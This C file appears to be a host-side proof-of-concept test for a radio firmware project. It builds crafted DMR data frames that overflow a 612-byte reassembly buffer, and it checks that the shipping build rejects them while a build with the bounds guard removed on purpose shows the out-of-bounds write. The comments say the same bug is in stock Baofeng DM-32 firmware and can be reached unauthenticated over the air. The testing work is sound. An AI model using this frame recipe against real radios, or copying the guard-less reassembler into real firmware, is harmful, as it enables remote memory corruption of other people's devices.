// SPDX-License-Identifier: MIT
// Copyright (c) 2026 The RadioFoundry Authors
/*
 * Host proof-of-concept for the DMR data-block reassembler out-of-bounds write
 * (CWE-787 -> CWE-123), a port of the stock Baofeng DM-32 ".032" firmware bug #2
 * into the open RadioFoundry reassembler for study.
 *
 *   SAFE build  (shipping code):     make -C tests/host dmrDataVulnDemoTest SANITIZE=1
 *   VULN build  (demo bug restored): make -C tests/host dmrDataVulnDemoTestVuln SANITIZE=1
 *
 * Both builds are fed the IDENTICAL attack: a DMR data header that declares many
 * blocks-to-follow, then a train of rate-1/2 data blocks whose running total runs
 * past the 612-byte reassembly buffer (dmrDataRxPacket.data[DMR_DATA_MAX_PACKET]).
 *
 *   SAFE : the `(rxBytes + len) > DMR_DATA_MAX_PACKET` guard rejects the block that
 *          would overflow -> dmrDataRxBurst() returns DMR_DATA_RX_ERROR, no OOB.
 *   VULN : the guard is #if'd out (CONFIG_VULN_DEMO_REASSEMBLER=1) -> the memcpy
 *          writes past data[] into the adjacent redzone -> AddressSanitizer aborts
 *          with a global-buffer-overflow WRITE, proving the write primitive.
 *
 * Position (WHERE) is Sigma(block length) = chosen by how many blocks are sent;
 * content (WHAT) is the block payload = chosen by the sender. Unauthenticated,
 * no pairing: the radio only has to be monitoring the channel.
 */

#include <stdio.h>
#include <string.h>
#include "dmr/dmrData.h"

// --- CRC-16 identical to core/dmr/dmrData.c (so our crafted header is accepted) ---
static uint16_t crc16(const uint8_t *buf, uint8_t mask)
{
	uint16_t crc = 0;
	for (int i = 0; i < 10; i++)
	{
		crc ^= buf[i] << 8;
		for (int bit = 0; bit < 8; bit++)
		{
			crc = (crc & 0x8000) ? ((crc << 1) ^ 0x1021) : (crc << 1);
		}
	}
	return ~crc ^ ((mask << 8) | mask);
}

static void addCRC16(uint8_t *buf, uint8_t mask)
{
	uint16_t crc = crc16(buf, mask);
	buf[10] = crc >> 8;
	buf[11] = crc & 0xFF;
}

static void putId(uint8_t *p, uint32_t id)
{
	p[0] = (id >> 16) & 0xFF;
	p[1] = (id >> 8) & 0xFF;
	p[2] = id & 0xFF;
}

// An unconfirmed DMR data header (DPF 2) declaring `blocks` rate-1/2 blocks to follow.
static void makeHeader(dmrBurst_t *b, uint32_t dst, uint32_t src, uint8_t blocks)
{
	memset(b, 0, sizeof(*b));
	b->dataType = DMR_TYPE_DATA_HEADER;
	b->length   = 12;
	uint8_t *h = b->payload;
	h[0] = DMR_DPF_UNCONFIRMED;              // group=0, responseReq=0, DPF=2
	h[1] = (DMR_SAP_SHORT_DATA << 4);        // SAP in high nibble
	putId(&h[2], dst);
	putId(&h[5], src);
	h[8] = 0x80 | (blocks & 0x7F);           // firstTry=1, blocksToFollow=blocks
	h[9] = 0x00;
	addCRC16(h, 0xCC);                        // data-header CRC mask
}

static void makeRate12Block(dmrBurst_t *b, uint8_t fill)
{
	memset(b, 0, sizeof(*b));
	b->dataType = DMR_TYPE_RATE_1_2;
	b->length   = DMR_BURST_PAYLOAD_MAX;     // 24 bytes on air; skip=0 for unconfirmed
	memset(b->payload, fill, b->length);
}

int main(void)
{
	// How many rate-1/2 blocks does it take to run &data[rxBytes] past the buffer?
	const int blockLen   = DMR_BURST_PAYLOAD_MAX;                       // 24
	const int overflowAt = (DMR_DATA_MAX_PACKET / blockLen) + 1;        // 26th block (25*24=600, 26*24=624)
	const uint8_t declaredBlocks = 60;                                 // header lies big; <=127

#if defined(CONFIG_VULN_DEMO_REASSEMBLER) && CONFIG_VULN_DEMO_REASSEMBLER
	printf("# VULN build (CONFIG_VULN_DEMO_REASSEMBLER=1): stock DM-32 bug #2 restored.\n");
	printf("# Expect AddressSanitizer to abort on the out-of-bounds WRITE at block %d.\n", overflowAt);
#else
	printf("# SAFE build (shipping code): the bounds guard is present.\n");
	printf("# Expect dmrDataRxBurst() to reject the overflowing block %d with RX_ERROR.\n", overflowAt);
#endif
	printf("# buffer = dmrDataRxPacket.data[%d], block = %d bytes, header declares %u blocks\n",
	       DMR_DATA_MAX_PACKET, blockLen, declaredBlocks);

	dmrDataRxReset();

	dmrBurst_t hdr;
	makeHeader(&hdr, 0xFF0002 /*dst*/, 9997008 /*src*/, declaredBlocks);
	if (dmrDataRxBurst(&hdr) != DMR_DATA_RX_NONE)
	{
		printf("FAIL: header was not accepted (CRC/parse) -- harness bug\n");
		return 2;
	}

	dmrBurst_t blk;
	for (int i = 0; i < declaredBlocks; i++)
	{
		makeRate12Block(&blk, 0x41 + (i & 0x0F));   // attacker-chosen content
		dmrDataRxResult_t r = dmrDataRxBurst(&blk);  // <-- OOB WRITE happens here in the VULN build

		if (r == DMR_DATA_RX_ERROR)
		{
#if defined(CONFIG_VULN_DEMO_REASSEMBLER) && CONFIG_VULN_DEMO_REASSEMBLER
			printf("FAIL: VULN build rejected block %d instead of overflowing\n", i + 1);
			return 1;
#else
			if ((i + 1) != overflowAt)
			{
				printf("FAIL: SAFE build rejected at block %d, expected %d\n", i + 1, overflowAt);
				return 1;
			}
			printf("PASS: SAFE build rejected the overflowing block %d with RX_ERROR; no OOB write.\n", i + 1);
			return 0;
#endif
		}
	}

#if defined(CONFIG_VULN_DEMO_REASSEMBLER) && CONFIG_VULN_DEMO_REASSEMBLER
	// If we reach here the memcpy already ran past data[] but ASan was not linked in.
	printf("FAIL(no-asan): VULN build fed all blocks without abort -- rebuild with SANITIZE=1\n");
	return 1;
#else
	printf("FAIL: SAFE build never rejected the oversized train (guard missing?)\n");
	return 1;
#endif
}
